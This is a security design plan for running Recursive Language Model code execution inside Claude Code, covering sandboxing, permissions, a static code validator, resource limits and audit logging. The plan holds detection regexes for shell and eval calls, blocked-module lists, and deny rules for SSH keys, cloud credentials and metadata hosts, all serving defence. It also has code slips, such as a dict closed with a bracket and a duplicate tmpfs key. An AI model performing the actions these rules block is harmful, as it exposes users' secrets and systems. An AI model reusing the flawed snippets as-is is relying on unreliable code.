# RLM + Claude Code Integration Plan: Security and Sandboxing

**Agent 3 of 6 - Security Architecture Focus**
**Date:** 2026-01-04

---

## Executive Summary

This document provides a comprehensive security analysis and integration plan for incorporating RLM (Recursive Language Models) into Claude Code as a skill. RLM enables LLMs to recursively decompose tasks and execute Python code in REPL environments. While powerful, this introduces significant security considerations that must be addressed before deployment.

**Key Security Concerns:**
1. Arbitrary code execution from LLM-generated content
2. Potential for data exfiltration and system compromise
3. Resource exhaustion attacks
4. Injection attacks through context manipulation
5. Cross-session contamination

---

## Table of Contents

1. [Security Architecture](#1-security-architecture)
2. [Permission Model](#2-permission-model)
3. [Sandboxing Strategy](#3-sandboxing-strategy)
4. [Code Validation](#4-code-validation)
5. [Resource Limits](#5-resource-limits)
6. [Audit Trail](#6-audit-trail)
7. [Error Isolation](#7-error-isolation)
8. [Security-Focused Implementation](#8-security-focused-implementation)
9. [Threat Model](#9-threat-model)
10. [Enterprise Compliance](#10-enterprise-compliance)

---

## 1. Security Architecture

### 1.1 Current State Analysis

The RLM codebase provides three environment types with varying isolation levels:

#### LocalREPL (`/home/user/rlm/rlm/environments/local_repl.py`)

**Critical Security Issues Identified:**

```python
# Line 82-83: DANGEROUS - These allow full system access
"__import__": __import__,
"open": open,
```

The `_SAFE_BUILTINS` dictionary blocks `eval`, `exec`, `compile`, but:
- `__import__` allows importing ANY module including `os`, `subprocess`, `socket`
- `open` allows reading/writing any file the process can access
- Code still runs in the host process via `exec()` (line 272)

**Risk Level: CRITICAL for production use**

#### DockerREPL (`/home/user/rlm/rlm/environments/docker_repl.py`)

- Better isolation via container
- Volume mount (`-v {temp_dir}:/workspace`) limits file access
- Still runs on same machine, shares kernel
- `host.docker.internal` networking could leak internal services

**Risk Level: MEDIUM - acceptable for development**

#### ModalREPL (`/home/user/rlm/rlm/environments/modal_repl.py`)

- Complete isolation on remote infrastructure
- Separate network, filesystem, and process space
- Broker-based communication pattern is secure
- Encrypted tunnel for LLM requests

**Risk Level: LOW - recommended for production**

### 1.2 Proposed Security Architecture for Claude Code

```
+------------------------------------------------------------------+
|                        Claude Code Host                           |
|  +------------------------------------------------------------+  |
|  |                   RLM Skill Controller                      |  |
|  |  - Permission Validator                                     |  |
|  |  - Code Pre-Sanitizer                                       |  |
|  |  - Audit Logger                                             |  |
|  +------------------------------------------------------------+  |
|                              |                                    |
|                    [Sandboxed Channel]                            |
|                              |                                    |
|  +------------------------------------------------------------+  |
|  |              Sandbox Orchestrator                           |  |
|  |  - Environment Selection (Docker/Modal)                     |  |
|  |  - Resource Monitor                                         |  |
|  |  - Timeout Enforcer                                         |  |
|  +------------------------------------------------------------+  |
|                              |                                    |
+------------------------------------------------------------------+
          |                                    |
   [Docker Container]                  [Modal Sandbox]
   - Resource limited                  - Fully isolated
   - Network restricted                - Cloud-based
   - Read-only mounts                  - Auto-cleanup
```

### 1.3 Defense-in-Depth Layers

| Layer | Component | Purpose |
|-------|-----------|---------|
| L1 | Permission Check | Validate user has granted RLM capability |
| L2 | Code Pre-Scanner | Static analysis before execution |
| L3 | Sandbox Selection | Choose appropriate isolation level |
| L4 | Runtime Isolation | Container/VM boundary enforcement |
| L5 | Resource Limits | Prevent DoS via limits |
| L6 | Network Isolation | Restrict outbound connections |
| L7 | Audit Logging | Full traceability |

---

## 2. Permission Model

### 2.1 Claude Code Permission Integration

RLM should integrate with Claude Code's existing permission system. Proposed permission levels:

```typescript
interface RLMPermissions {
  // Core permissions
  enabled: boolean;           // Can RLM be used at all?

  // Environment permissions
  allowLocalExecution: boolean;    // DISCOURAGED - only for testing
  allowDockerExecution: boolean;   // Default for local use
  allowModalExecution: boolean;    // Default for cloud/production

  // Scope permissions
  fileSystemScope: 'none' | 'workspace' | 'custom';
  networkScope: 'none' | 'localhost' | 'allowed_hosts';
  allowedHosts: string[];

  // Resource permissions
  maxExecutionTimeMs: number;      // Default: 60000 (1 min)
  maxMemoryMB: number;             // Default: 512
  maxIterations: number;           // Default: 30

  // Data permissions
  canAccessContext: boolean;       // Can RLM see user context?
  canAccessFiles: boolean;         // Can RLM read project files?
  sensitivePathPatterns: string[]; // Paths to never access
}
```

### 2.2 Permission Escalation Flow

```
User Request
    |
    v
[Check RLM Enabled?] --No--> Reject
    |
    Yes
    v
[Task Requires Execution?]
    |
    Yes
    v
[User Approved Execution?] --No--> Prompt User
    |
    Yes
    v
[Select Sandbox Level]
    |
    v
[Execute with Minimum Necessary Permissions]
```

### 2.3 File Access Scoping

```python
class FileAccessPolicy:
    def __init__(self, workspace_root: str, permissions: RLMPermissions):
        self.workspace_root = os.path.abspath(workspace_root)
        self.permissions = permissions

    def is_path_allowed(self, path: str) -> bool:
        abs_path = os.path.abspath(path)

        # Never allow access to sensitive paths
        for pattern in self.permissions.sensitivePathPatterns:
            if fnmatch.fnmatch(abs_path, pattern):
                return False

        # Check scope
        if self.permissions.fileSystemScope == 'none':
            return False
        elif self.permissions.fileSystemScope == 'workspace':
            return abs_path.startswith(self.workspace_root)
        else:
            # Custom paths defined elsewhere
            return self._check_custom_paths(abs_path)

    # Default sensitive patterns
    DEFAULT_SENSITIVE_PATTERNS = [
        '*/.env*',
        '*/.git/config',
        '*/.ssh/*',
        '*/.aws/*',
        '*/credentials*',
        '*/secrets*',
        '*/*.pem',
        '*/*.key',
    ]
```

### 2.4 Network Access Policy

```python
class NetworkPolicy:
    # Block by default - allowlist approach
    BLOCKED_PORTS = [22, 23, 3389]  # SSH, Telnet, RDP
    BLOCKED_HOSTS = [
        'localhost',
        '127.0.0.1',
        '169.254.169.254',  # AWS metadata
        '::1',
        'metadata.google.internal',
    ]

    def __init__(self, scope: str, allowed_hosts: list[str]):
        self.scope = scope
        self.allowed_hosts = allowed_hosts

    def is_allowed(self, host: str, port: int) -> bool:
        if self.scope == 'none':
            return False
        if host in self.BLOCKED_HOSTS:
            return False
        if port in self.BLOCKED_PORTS:
            return False
        if self.scope == 'allowed_hosts':
            return host in self.allowed_hosts
        return True
```

---

## 3. Sandboxing Strategy

### 3.1 Environment Comparison Matrix

| Feature | LocalREPL | DockerREPL | ModalREPL |
|---------|-----------|------------|-----------|
| **Isolation Level** | None (same process) | Process + Filesystem | Full VM |
| **Security Risk** | CRITICAL | MEDIUM | LOW |
| **Startup Time** | ~0ms | ~2-5s | ~5-10s |
| **Network Isolation** | None | Configurable | Full |
| **Resource Limits** | None | Docker limits | Modal limits |
| **Cost** | Free | Free | Pay-per-use |
| **Suitable For** | NEVER in production | Development | Production |
| **State Persistence** | In-memory | Volume mount | Dill serialization |

### 3.2 Recommendation: Hybrid Approach

For Claude Code integration, I recommend:

1. **Default Environment: DockerREPL** (for local Claude Code)
   - Good balance of security and performance
   - Works offline
   - User controls their Docker configuration

2. **Cloud/Enterprise Environment: ModalREPL**
   - Full isolation for sensitive workloads
   - No local Docker dependency
   - Better for untrusted inputs

3. **LocalREPL: DEPRECATED** for Claude Code
   - Only available with explicit `--unsafe-local-execution` flag
   - Requires user acknowledgment of risks
   - Should emit warnings in logs

### 3.3 Docker Hardening Configuration

The current DockerREPL needs hardening. Proposed secure configuration:

```python
SECURE_DOCKER_CONFIG = {
    # Resource limits
    "--memory": "512m",
    "--memory-swap": "512m",
    "--cpus": "1.0",
    "--pids-limit": "100",

    # Security options
    "--security-opt": "no-new-privileges",
    "--cap-drop": "ALL",
    "--read-only": True,  # Root filesystem read-only

    # Network isolation
    "--network": "none",  # No network by default

    # User namespace
    "--userns": "host",  # Or configure user namespace remapping

    # Temporary filesystem for writes
    "--tmpfs": "/tmp:rw,noexec,nosuid,size=64m",
    "--tmpfs": "/workspace:rw,noexec,nosuid,size=128m",
}
```

### 3.4 Enhanced DockerREPL Implementation

```python
class SecureDockerREPL(DockerREPL):
    """Security-hardened Docker REPL for Claude Code."""

    SECURITY_OPTS = [
        "--memory=512m",
        "--memory-swap=512m",
        "--cpus=1.0",
        "--pids-limit=100",
        "--security-opt=no-new-privileges",
        "--cap-drop=ALL",
        "--read-only",
        "--network=none",
    ]

    def __init__(
        self,
        image: str = "python:3.11-slim",
        timeout_seconds: int = 60,
        max_output_bytes: int = 1_000_000,
        **kwargs
    ):
        self.timeout_seconds = timeout_seconds
        self.max_output_bytes = max_output_bytes
        super().__init__(image=image, **kwargs)

    def setup(self):
        """Start container with security hardening."""
        # Build the docker run command with security options
        cmd = [
            "docker", "run",
            "-d", "--rm",
            *self.SECURITY_OPTS,
            "-v", f"{self.temp_dir}:/workspace:rw",
            "--tmpfs", "/tmp:rw,noexec,nosuid,size=64m",
            self.image,
            "tail", "-f", "/dev/null",
        ]

        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode != 0:
            raise RuntimeError(f"Failed to start secure container: {result.stderr}")

        self.container_id = result.stdout.strip()

        # Install minimal dependencies
        subprocess.run(
            ["docker", "exec", self.container_id,
             "pip", "install", "-q", "--no-cache-dir", "dill"],
            capture_output=True,
            timeout=30,
        )

    def execute_code(self, code: str) -> REPLResult:
        """Execute code with timeout enforcement."""
        try:
            # Use docker exec with timeout
            result = subprocess.run(
                ["docker", "exec", self.container_id, "timeout",
                 str(self.timeout_seconds), "python", "-c", self._build_script(code)],
                capture_output=True,
                text=True,
                timeout=self.timeout_seconds + 5,  # Buffer for docker overhead
            )
            # Truncate output if too large
            stdout = result.stdout[:self.max_output_bytes]
            stderr = result.stderr[:self.max_output_bytes]
            return self._parse_result(stdout, stderr)
        except subprocess.TimeoutExpired:
            return REPLResult(
                stdout="",
                stderr="Execution timed out",
                locals={},
                execution_time=self.timeout_seconds,
                rlm_calls=[],
            )
```

---

## 4. Code Validation

### 4.1 Static Analysis Before Execution

Code generated by the LLM should be scanned before execution:

```python
import ast
import re
from dataclasses import dataclass
from enum import Enum

class RiskLevel(Enum):
    SAFE = 0
    LOW = 1
    MEDIUM = 2
    HIGH = 3
    CRITICAL = 4

@dataclass
class CodeScanResult:
    allowed: bool
    risk_level: RiskLevel
    issues: list[str]
    blocked_patterns: list[str]

class RLMCodeValidator:
    """Static analysis validator for RLM-generated code."""

    # Patterns that indicate potentially dangerous code
    DANGEROUS_PATTERNS = {
        # Shell execution
        r'subprocess\s*\.': RiskLevel.HIGH,
        r'os\s*\.\s*system\s*\(': RiskLevel.CRITICAL,
        r'os\s*\.\s*popen\s*\(': RiskLevel.CRITICAL,
        r'os\s*\.\s*exec\w*\s*\(': RiskLevel.CRITICAL,
        r'commands\s*\.': RiskLevel.HIGH,

        # Code execution
        r'\beval\s*\(': RiskLevel.CRITICAL,
        r'\bexec\s*\(': RiskLevel.CRITICAL,
        r'\bcompile\s*\(': RiskLevel.HIGH,
        r'__import__\s*\(': RiskLevel.MEDIUM,

        # File system dangers
        r'shutil\s*\.\s*rmtree': RiskLevel.HIGH,
        r'os\s*\.\s*remove': RiskLevel.MEDIUM,
        r'os\s*\.\s*unlink': RiskLevel.MEDIUM,
        r'pathlib.*\.unlink': RiskLevel.MEDIUM,

        # Network operations (may need to allow based on policy)
        r'socket\s*\.': RiskLevel.MEDIUM,
        r'urllib\s*\.': RiskLevel.LOW,
        r'requests\s*\.': RiskLevel.LOW,
        r'httpx\s*\.': RiskLevel.LOW,

        # Privilege escalation
        r'ctypes\s*\.': RiskLevel.HIGH,
        r'cffi\s*\.': RiskLevel.HIGH,
        r'pickle\s*\.loads': RiskLevel.HIGH,  # Deserialization attacks

        # Information disclosure
        r'os\s*\.\s*environ': RiskLevel.MEDIUM,
        r'getpass\s*\.': RiskLevel.MEDIUM,
    ]

    # Modules that should never be imported
    BLOCKED_MODULES = {
        'subprocess', 'commands', 'pty', 'pdb',
        'ctypes', 'cffi', 'multiprocessing',
        'signal',  # Could manipulate process signals
    }

    # Modules that require elevated permissions
    ELEVATED_MODULES = {
        'socket', 'ssl', 'urllib', 'http',
        'requests', 'httpx', 'aiohttp',
        'ftplib', 'smtplib', 'imaplib',
        'paramiko', 'fabric',
    }

    def __init__(self, permissions: 'RLMPermissions'):
        self.permissions = permissions

    def validate(self, code: str) -> CodeScanResult:
        """Validate code before execution."""
        issues = []
        blocked_patterns = []
        max_risk = RiskLevel.SAFE

        # Pattern matching
        for pattern, risk in self.DANGEROUS_PATTERNS.items():
            if re.search(pattern, code):
                if risk.value > max_risk.value:
                    max_risk = risk
                if risk == RiskLevel.CRITICAL:
                    blocked_patterns.append(pattern)
                    issues.append(f"Critical pattern detected: {pattern}")
                elif risk == RiskLevel.HIGH:
                    issues.append(f"High-risk pattern detected: {pattern}")

        # AST analysis for imports
        try:
            tree = ast.parse(code)
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for alias in node.names:
                        self._check_import(alias.name, issues, blocked_patterns)
                elif isinstance(node, ast.ImportFrom):
                    if node.module:
                        self._check_import(node.module, issues, blocked_patterns)
        except SyntaxError:
            issues.append("Code contains syntax errors")

        # Determine if execution is allowed
        allowed = len(blocked_patterns) == 0 and max_risk != RiskLevel.CRITICAL

        return CodeScanResult(
            allowed=allowed,
            risk_level=max_risk,
            issues=issues,
            blocked_patterns=blocked_patterns,
        )

    def _check_import(self, module: str, issues: list, blocked: list):
        """Check if module import is allowed."""
        root_module = module.split('.')[0]

        if root_module in self.BLOCKED_MODULES:
            blocked.append(f"import {module}")
            issues.append(f"Blocked module import: {module}")
        elif root_module in self.ELEVATED_MODULES:
            if self.permissions.networkScope == 'none':
                issues.append(f"Network module {module} blocked by policy")
                blocked.append(f"import {module}")
```

### 4.2 Injection Attack Prevention

The current code constructs code strings that could be vulnerable to injection:

```python
# VULNERABLE: current load_context in docker_repl.py (line 253-256)
escaped = context_payload.replace("\\", "\\\\").replace('"""', '\\"\\"\\"')
self.execute_code(f'context = """{escaped}"""')
```

**Secure Alternative:**

```python
def load_context_secure(self, context_payload: dict | list | str):
    """Load context using base64 encoding to prevent injection."""
    import base64
    import json

    if isinstance(context_payload, str):
        encoded = base64.b64encode(context_payload.encode()).decode()
        self.execute_code(
            f"import base64; context = base64.b64decode('{encoded}').decode()"
        )
    else:
        json_str = json.dumps(context_payload)
        encoded = base64.b64encode(json_str.encode()).decode()
        self.execute_code(
            f"import base64, json; context = json.loads(base64.b64decode('{encoded}').decode())"
        )
```

### 4.3 Code Sanitization Pipeline

```
Raw LLM Output
      |
      v
[Extract Code Blocks] --> Parsing validation
      |
      v
[Normalize Code] --> Remove potentially hidden characters
      |
      v
[Static Analysis] --> Pattern matching + AST
      |
      v
[Permission Check] --> Based on detected operations
      |
      v
[Sandbox Selection] --> Based on risk level
      |
      v
[Execution]
```

---

## 5. Resource Limits

### 5.1 Current State

The RLM codebase has minimal resource limiting:
- `max_iterations` in RLM class (default: 30)
- Modal sandbox has `timeout` parameter
- No memory limits, CPU limits, or output size limits

### 5.2 Proposed Resource Limits

```python
@dataclass
class ResourceLimits:
    # Time limits
    max_execution_time_seconds: int = 60      # Per code block
    max_total_time_seconds: int = 300         # Per RLM completion
    max_llm_query_time_seconds: int = 120     # Per sub-LLM call

    # Memory limits
    max_memory_mb: int = 512
    max_output_size_bytes: int = 1_000_000    # 1MB output cap

    # Iteration limits
    max_iterations: int = 30
    max_code_blocks_per_iteration: int = 10
    max_llm_calls_per_iteration: int = 20
    max_total_llm_calls: int = 100

    # Code limits
    max_code_block_size_chars: int = 50_000
    max_recursion_depth: int = 100            # Python recursion

    # Process limits
    max_processes: int = 10                   # For containers
    max_open_files: int = 100
```

### 5.3 Resource Monitoring Implementation

```python
import resource
import signal
import threading
from contextlib import contextmanager

class ResourceMonitor:
    """Monitor and enforce resource limits during RLM execution."""

    def __init__(self, limits: ResourceLimits):
        self.limits = limits
        self.start_time = None
        self.llm_call_count = 0
        self.total_output_size = 0

    @contextmanager
    def execution_context(self):
        """Context manager for monitored execution."""
        self.start_time = time.time()

        # Set up timeout
        def timeout_handler(signum, frame):
            raise TimeoutError("RLM execution exceeded time limit")

        old_handler = signal.signal(signal.SIGALRM, timeout_handler)
        signal.alarm(self.limits.max_total_time_seconds)

        try:
            yield self
        finally:
            signal.alarm(0)
            signal.signal(signal.SIGALRM, old_handler)

    def check_time(self):
        """Check if we're within time limits."""
        if self.start_time is None:
            return True
        elapsed = time.time() - self.start_time
        if elapsed > self.limits.max_total_time_seconds:
            raise TimeoutError(f"Total execution time ({elapsed:.1f}s) exceeded limit")
        return True

    def record_llm_call(self):
        """Record an LLM call and check limits."""
        self.llm_call_count += 1
        if self.llm_call_count > self.limits.max_total_llm_calls:
            raise ResourceLimitError(
                f"LLM call limit ({self.limits.max_total_llm_calls}) exceeded"
            )

    def record_output(self, output: str):
        """Record output size and check limits."""
        self.total_output_size += len(output.encode())
        if self.total_output_size > self.limits.max_output_size_bytes:
            raise ResourceLimitError("Output size limit exceeded")

class ResourceLimitError(Exception):
    """Raised when a resource limit is exceeded."""
    pass
```

### 5.4 Container Resource Limits

For Docker, set limits via the run command:

```python
DOCKER_RESOURCE_ARGS = [
    # Memory
    "--memory=512m",
    "--memory-swap=512m",
    "--memory-reservation=256m",

    # CPU
    "--cpus=1.0",
    "--cpu-shares=512",

    # I/O
    "--device-read-bps=/dev/sda:10mb",
    "--device-write-bps=/dev/sda:10mb",

    # Processes
    "--pids-limit=100",

    # Storage
    "--storage-opt=size=1G",
]
```

For Modal, use the sandbox configuration:

```python
modal.Sandbox.create(
    app=app,
    image=image,
    timeout=300,           # 5 minute timeout
    memory=512,            # 512 MB memory
    cpu=1.0,               # 1 CPU core
)
```

---

## 6. Audit Trail

### 6.1 Current Logging Gaps

The existing `RLMLogger` (`/home/user/rlm/rlm/logger/rlm_logger.py`) logs:
- Metadata about RLM configuration
- Each iteration with prompts, responses, code blocks

**Missing security-relevant information:**
- Permission decisions
- Code validation results
- Resource usage metrics
- Error and exception details
- Sandbox events (start, stop, cleanup)

### 6.2 Security Audit Logger Design

```python
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum
import json
import hashlib
import uuid

class AuditEventType(Enum):
    # Session events
    SESSION_START = "session_start"
    SESSION_END = "session_end"

    # Permission events
    PERMISSION_CHECK = "permission_check"
    PERMISSION_GRANTED = "permission_granted"
    PERMISSION_DENIED = "permission_denied"

    # Code events
    CODE_RECEIVED = "code_received"
    CODE_VALIDATED = "code_validated"
    CODE_BLOCKED = "code_blocked"
    CODE_EXECUTED = "code_executed"

    # Sandbox events
    SANDBOX_CREATED = "sandbox_created"
    SANDBOX_DESTROYED = "sandbox_destroyed"
    SANDBOX_ERROR = "sandbox_error"

    # Resource events
    RESOURCE_LIMIT_APPROACHED = "resource_limit_approached"
    RESOURCE_LIMIT_EXCEEDED = "resource_limit_exceeded"

    # LLM events
    LLM_QUERY_START = "llm_query_start"
    LLM_QUERY_COMPLETE = "llm_query_complete"
    LLM_QUERY_ERROR = "llm_query_error"

    # Error events
    EXECUTION_ERROR = "execution_error"
    SECURITY_VIOLATION = "security_violation"

@dataclass
class AuditEvent:
    event_id: str = field(default_factory=lambda: str(uuid.uuid4()))
    timestamp: str = field(default_factory=lambda: datetime.utcnow().isoformat())
    session_id: str = ""
    event_type: AuditEventType = AuditEventType.SESSION_START
    severity: str = "INFO"  # INFO, WARNING, ERROR, CRITICAL
    details: dict = field(default_factory=dict)
    code_hash: str = ""  # SHA256 of code if applicable
    user_context: dict = field(default_factory=dict)

    def to_dict(self) -> dict:
        return {
            "event_id": self.event_id,
            "timestamp": self.timestamp,
            "session_id": self.session_id,
            "event_type": self.event_type.value,
            "severity": self.severity,
            "details": self.details,
            "code_hash": self.code_hash,
            "user_context": self.user_context,
        }

class SecurityAuditLogger:
    """Comprehensive security audit logger for RLM execution."""

    def __init__(self, log_dir: str, session_id: str = None):
        self.log_dir = log_dir
        self.session_id = session_id or str(uuid.uuid4())
        os.makedirs(log_dir, exist_ok=True)

        # Create session-specific log file
        timestamp = datetime.now().strftime("%Y-%m-%d")
        self.log_file = os.path.join(
            log_dir,
            f"rlm_security_{timestamp}.jsonl"
        )

        # Start session
        self._log(AuditEvent(
            session_id=self.session_id,
            event_type=AuditEventType.SESSION_START,
            details={"log_file": self.log_file}
        ))

    def _log(self, event: AuditEvent):
        """Write event to log file."""
        event.session_id = self.session_id
        with open(self.log_file, "a") as f:
            json.dump(event.to_dict(), f)
            f.write("\n")

    def log_code_validation(self, code: str, result: CodeScanResult):
        """Log code validation result."""
        code_hash = hashlib.sha256(code.encode()).hexdigest()

        if result.allowed:
            event_type = AuditEventType.CODE_VALIDATED
            severity = "INFO" if result.risk_level == RiskLevel.SAFE else "WARNING"
        else:
            event_type = AuditEventType.CODE_BLOCKED
            severity = "WARNING"

        self._log(AuditEvent(
            event_type=event_type,
            severity=severity,
            code_hash=code_hash,
            details={
                "allowed": result.allowed,
                "risk_level": result.risk_level.name,
                "issues": result.issues,
                "blocked_patterns": result.blocked_patterns,
                "code_preview": code[:200] + "..." if len(code) > 200 else code,
            }
        ))

    def log_execution(self, code: str, result: REPLResult, duration: float):
        """Log code execution result."""
        code_hash = hashlib.sha256(code.encode()).hexdigest()

        self._log(AuditEvent(
            event_type=AuditEventType.CODE_EXECUTED,
            severity="INFO" if not result.stderr else "WARNING",
            code_hash=code_hash,
            details={
                "duration_seconds": duration,
                "stdout_size": len(result.stdout),
                "stderr_size": len(result.stderr),
                "has_errors": bool(result.stderr),
                "llm_calls_made": len(result.rlm_calls),
            }
        ))

    def log_security_violation(self, violation_type: str, details: dict):
        """Log a security violation."""
        self._log(AuditEvent(
            event_type=AuditEventType.SECURITY_VIOLATION,
            severity="CRITICAL",
            details={
                "violation_type": violation_type,
                **details
            }
        ))

    def log_resource_limit(self, resource_type: str, current: float, limit: float):
        """Log when resource limit is approached or exceeded."""
        exceeded = current >= limit
        event_type = (
            AuditEventType.RESOURCE_LIMIT_EXCEEDED
            if exceeded
            else AuditEventType.RESOURCE_LIMIT_APPROACHED
        )

        self._log(AuditEvent(
            event_type=event_type,
            severity="ERROR" if exceeded else "WARNING",
            details={
                "resource_type": resource_type,
                "current_value": current,
                "limit_value": limit,
                "percentage": (current / limit) * 100 if limit > 0 else 0,
            }
        ))
```

### 6.3 Audit Log Retention and Rotation

```python
class AuditLogManager:
    """Manage audit log files with rotation and retention."""

    def __init__(
        self,
        log_dir: str,
        max_file_size_mb: int = 100,
        retention_days: int = 90
    ):
        self.log_dir = log_dir
        self.max_file_size = max_file_size_mb * 1024 * 1024
        self.retention_days = retention_days

    def rotate_if_needed(self, log_file: str):
        """Rotate log file if it exceeds max size."""
        if os.path.exists(log_file):
            if os.path.getsize(log_file) > self.max_file_size:
                timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                rotated = f"{log_file}.{timestamp}"
                os.rename(log_file, rotated)
                # Optionally compress
                import gzip
                with open(rotated, 'rb') as f_in:
                    with gzip.open(f"{rotated}.gz", 'wb') as f_out:
                        f_out.writelines(f_in)
                os.remove(rotated)

    def cleanup_old_logs(self):
        """Remove logs older than retention period."""
        cutoff = datetime.now() - timedelta(days=self.retention_days)
        for filename in os.listdir(self.log_dir):
            filepath = os.path.join(self.log_dir, filename)
            if os.path.isfile(filepath):
                mtime = datetime.fromtimestamp(os.path.getmtime(filepath))
                if mtime < cutoff:
                    os.remove(filepath)
```

---

## 7. Error Isolation

### 7.1 Error Propagation Concerns

RLM errors must not:
1. Crash the Claude Code process
2. Leak sensitive information in error messages
3. Leave sandbox resources orphaned
4. Corrupt session state

### 7.2 Error Isolation Architecture

```python
from contextlib import contextmanager
from typing import Optional, Tuple

class RLMErrorBoundary:
    """Isolate RLM errors from Claude Code."""

    def __init__(self, audit_logger: SecurityAuditLogger):
        self.audit_logger = audit_logger
        self.active_sandbox = None

    @contextmanager
    def safe_execution(self):
        """Context manager that catches and handles all RLM errors."""
        try:
            yield
        except TimeoutError as e:
            self.audit_logger.log_resource_limit("time", float("inf"), 0)
            raise RLMTimeoutError("RLM execution timed out") from e
        except ResourceLimitError as e:
            self.audit_logger.log_security_violation("resource_limit", {"error": str(e)})
            raise RLMResourceError(str(e)) from e
        except PermissionError as e:
            self.audit_logger.log_security_violation("permission", {"error": str(e)})
            raise RLMPermissionError("Access denied") from e
        except Exception as e:
            # Sanitize error message to prevent information leakage
            sanitized = self._sanitize_error(e)
            self.audit_logger.log_execution_error(str(e), sanitized)
            raise RLMExecutionError(sanitized) from e
        finally:
            # Always cleanup sandbox
            self._cleanup_sandbox()

    def _sanitize_error(self, error: Exception) -> str:
        """Remove potentially sensitive information from error messages."""
        error_str = str(error)

        # Remove file paths that might reveal system structure
        error_str = re.sub(r'/home/\w+/[^\s]+', '[PATH]', error_str)
        error_str = re.sub(r'/Users/\w+/[^\s]+', '[PATH]', error_str)
        error_str = re.sub(r'C:\\Users\\[^\s]+', '[PATH]', error_str)

        # Remove IP addresses
        error_str = re.sub(r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}', '[IP]', error_str)

        # Remove potential secrets (anything that looks like a token/key)
        error_str = re.sub(r'[A-Za-z0-9+/]{20,}={0,2}', '[REDACTED]', error_str)

        return error_str

    def _cleanup_sandbox(self):
        """Ensure sandbox is properly cleaned up."""
        if self.active_sandbox:
            try:
                self.active_sandbox.cleanup()
            except Exception:
                pass  # Best effort cleanup
            self.active_sandbox = None

# Custom exceptions for RLM
class RLMError(Exception):
    """Base class for RLM errors."""
    pass

class RLMTimeoutError(RLMError):
    """Raised when RLM execution times out."""
    pass

class RLMResourceError(RLMError):
    """Raised when RLM exceeds resource limits."""
    pass

class RLMPermissionError(RLMError):
    """Raised when RLM lacks required permissions."""
    pass

class RLMExecutionError(RLMError):
    """Raised when RLM code execution fails."""
    pass

class RLMValidationError(RLMError):
    """Raised when code validation fails."""
    pass
```

### 7.3 Graceful Degradation

```python
class RLMFallbackHandler:
    """Handle RLM failures gracefully."""

    def __init__(self, base_client: BaseLM):
        self.base_client = base_client
        self.fallback_count = 0
        self.max_fallbacks = 3

    def handle_rlm_failure(
        self,
        error: RLMError,
        original_prompt: str
    ) -> Tuple[str, bool]:
        """
        Handle RLM failure and potentially fall back to regular LLM.

        Returns:
            Tuple of (response, used_fallback)
        """
        self.fallback_count += 1

        if self.fallback_count > self.max_fallbacks:
            return (
                "RLM execution failed multiple times. Please try a simpler request.",
                True
            )

        if isinstance(error, RLMTimeoutError):
            # For timeouts, try simpler approach
            return self._fallback_simple(original_prompt), True

        if isinstance(error, RLMValidationError):
            # Code was blocked - explain why
            return (
                f"The generated code was blocked for security reasons. "
                f"Attempting alternative approach.",
                True
            )

        # Generic fallback
        return self._fallback_simple(original_prompt), True

    def _fallback_simple(self, prompt: str) -> str:
        """Fall back to simple LLM completion without code execution."""
        fallback_prompt = (
            "Please answer this question directly without using code execution: "
            + prompt
        )
        return self.base_client.completion(fallback_prompt)
```

---

## 8. Security-Focused Implementation

### 8.1 Implementation Phases

#### Phase 1: Core Security Infrastructure (Week 1-2)

1. **Implement CodeValidator**
   - Static analysis patterns
   - AST-based import checking
   - Integration with permission model

2. **Implement SecurityAuditLogger**
   - Event types and logging
   - Log rotation
   - Integration points

3. **Harden DockerREPL**
   - Security options
   - Resource limits
   - Timeout enforcement

#### Phase 2: Integration Layer (Week 2-3)

4. **Create RLM Skill Controller**
   - Permission checking
   - Code validation pipeline
   - Sandbox orchestration

5. **Implement Error Boundary**
   - Exception handling
   - Error sanitization
   - Fallback mechanisms

6. **Add Resource Monitor**
   - Time tracking
   - LLM call counting
   - Output size limits

#### Phase 3: Testing and Hardening (Week 3-4)

7. **Security Testing**
   - Injection attack tests
   - Resource exhaustion tests
   - Permission bypass tests

8. **Integration Testing**
   - Claude Code integration
   - End-to-end workflows
   - Error recovery

9. **Documentation**
   - Security guidelines
   - Configuration options
   - Troubleshooting

### 8.2 Secure RLM Skill Implementation

```python
"""
RLM Skill for Claude Code - Security-Focused Implementation
"""

from dataclasses import dataclass
from typing import Optional
import uuid

@dataclass
class RLMSkillConfig:
    """Configuration for RLM skill."""
    environment: str = "docker"  # docker, modal, or local (discouraged)
    max_iterations: int = 30
    timeout_seconds: int = 300
    require_approval: bool = True  # Require user approval for code execution
    audit_log_dir: str = ".claude/rlm_audit"

class RLMSkill:
    """
    RLM Skill for Claude Code with comprehensive security.
    """

    SKILL_NAME = "rlm"
    SKILL_DESCRIPTION = "Recursive Language Model for complex multi-step reasoning"

    def __init__(
        self,
        config: RLMSkillConfig,
        permissions: 'RLMPermissions',
    ):
        self.config = config
        self.permissions = permissions
        self.session_id = str(uuid.uuid4())

        # Initialize security components
        self.audit_logger = SecurityAuditLogger(
            log_dir=config.audit_log_dir,
            session_id=self.session_id
        )
        self.code_validator = RLMCodeValidator(permissions)
        self.resource_monitor = ResourceMonitor(
            ResourceLimits(
                max_total_time_seconds=config.timeout_seconds,
                max_iterations=config.max_iterations,
            )
        )
        self.error_boundary = RLMErrorBoundary(self.audit_logger)

    def is_available(self) -> bool:
        """Check if RLM skill is available and permitted."""
        if not self.permissions.enabled:
            return False

        # Check environment availability
        if self.config.environment == "docker":
            return self._check_docker_available()
        elif self.config.environment == "modal":
            return self._check_modal_available()

        return False

    def _check_docker_available(self) -> bool:
        """Check if Docker is available."""
        try:
            result = subprocess.run(
                ["docker", "info"],
                capture_output=True,
                timeout=5
            )
            return result.returncode == 0
        except Exception:
            return False

    def _check_modal_available(self) -> bool:
        """Check if Modal is configured."""
        try:
            import modal
            return True
        except ImportError:
            return False

    async def execute(
        self,
        prompt: str,
        context: Optional[str] = None,
    ) -> str:
        """
        Execute RLM completion with full security measures.
        """
        # Log session start
        self.audit_logger._log(AuditEvent(
            event_type=AuditEventType.SESSION_START,
            details={"prompt_length": len(prompt)}
        ))

        with self.error_boundary.safe_execution():
            with self.resource_monitor.execution_context():
                # Select environment
                environment = self._create_environment()

                try:
                    # Create RLM instance
                    rlm = self._create_rlm(environment)

                    # Execute with monitoring
